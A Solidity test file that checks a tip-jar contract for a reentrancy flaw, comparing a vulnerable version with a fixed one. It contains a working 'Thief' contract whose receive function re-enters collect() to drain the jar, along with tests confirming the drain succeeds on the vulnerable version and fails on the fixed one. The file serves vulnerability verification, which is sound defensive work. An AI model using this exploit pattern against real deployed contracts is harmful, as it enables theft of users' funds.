// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {BzTipJar} from "../src/BzTipJar.sol";
import {BzTipJarFixed} from "../src/BzTipJarFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface I { function tip(address) external payable; function collect() external; }
contract Thief { I j; constructor(I _j) { j = _j; } function go() external payable { j.tip{value: msg.value}(address(this)); j.collect(); } receive() external payable { if (address(j).balance >= 1 ether) j.collect(); } }
contract Blitz_V01_Test {
    function _d(bool f) internal returns (I j) { j = f ? I(address(new BzTipJarFixed())) : I(address(new BzTipJar())); j.tip{value: 4 ether}(address(0xA11CE)); }
    function test_exploitWorksOnVulnerable() public { I j = _d(false); Thief t = new Thief(j); t.go{value: 1 ether}(); require(address(t).balance == 5 ether, "drained"); }
    function test_exploitFailsOnFixed() public { I j = _d(true); Thief t = new Thief(j); try t.go{value: 1 ether}() {} catch {} require(address(j).balance >= 4 ether, "safe"); }
    function _n(I j) internal { address a = address(0xA11CE); vm.prank(a); j.collect(); require(a.balance == 4 ether, "collected"); }
    function test_normalUseVulnerable() public { _n(_d(false)); }
    function test_normalUseFixed() public { _n(_d(true)); }
}
